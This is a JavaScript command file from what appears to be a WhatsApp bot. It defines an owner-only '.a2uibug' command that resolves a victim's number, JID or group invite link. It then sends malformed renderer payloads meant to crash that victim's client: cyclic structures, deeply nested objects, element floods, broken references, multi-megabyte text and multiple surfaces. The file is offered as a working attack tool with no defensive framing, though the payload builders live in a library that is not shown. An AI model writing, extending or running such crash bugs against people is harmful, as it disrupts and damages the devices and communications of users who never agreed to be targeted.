// language: JavaScript, file: commands/bug/a2uibug.js
'use strict';

const bug = require('../../lib/a2uiBug');

async function resolveJid(sock, raw) {
    if (!raw) return null;
    const s = String(raw).trim();
    if (s.endsWith('@g.us') || s.endsWith('@s.whatsapp.net') || s.endsWith('@lid')) return s;
    if (/^\d+$/.test(s.replace(/\D/g, ''))) return s.replace(/\D/g, '') + '@s.whatsapp.net';
    try {
        const code = s.split('/').pop().split('?')[0].trim();
        const info = await sock.groupGetInviteInfo(code);
        if (info?.id) return info.id;
    } catch {}
    return null;
}

module.exports = {
    name: 'a2uibug',
    aliases: ['uibug', 'a2uicrash'],
    category: 'bug',
    desc: 'Fire A2UI renderer bug (cycle/nest/flood/giant/multi)',
    usage: '.a2uibug <jid|number|group_link> <cycle|nest|flood|broken|giant|multi> [n]',
    ownerOnly: true,

    async execute(sock, msg, args, ctx) {
        const from = ctx?.from || msg.key.remoteJid;
        const reply = ctx?.reply
            ? (t) => ctx.reply(t)
            : (t) => sock.sendMessage(from, { text: String(t) }, { quoted: msg });

        const rawTarget = args?.[0];
        const type = String(args?.[1] || 'cycle').toLowerCase();
        const num = parseInt(args?.[2], 10);

        if (!rawTarget) {
            return reply('❌ Usage: .a2uibug <jid|number|link> <cycle|nest|flood|broken|giant|multi> [n]');
        }

        const target = await resolveJid(sock, rawTarget);
        if (!target) return reply('❌ Could not resolve target JID.');

        let payload;
        switch (type) {
            case 'cycle':
                payload = bug.buildCycle();
                break;
            case 'nest':
                payload = bug.buildDeepNest(Number.isFinite(num) ? num : 600);
                break;
            case 'flood':
                payload = bug.buildFlood(Number.isFinite(num) ? num : 5000);
                break;
            case 'broken':
                payload = bug.buildBrokenRefs();
                break;
            case 'giant':
                payload = bug.buildGiantText(Number.isFinite(num) ? num : 2 * 1024 * 1024);
                break;
            case 'multi':
                payload = bug.buildMultiSurface(Number.isFinite(num) ? num : 50);
                break;
            default:
                return reply('❌ Unknown type. Use: cycle | nest | flood | broken | giant | multi');
        }

        try {
            await reply(`💀 Firing A2UI bug [${type}] → ${target}`);
            await bug.sendA2UIBug(sock, target, payload, { quoted: msg });
        } catch (e) {
            console.error('[a2uibug]', e.message);
            await reply(`❌ Bug send failed: ${e.message}`);
        }
    }
};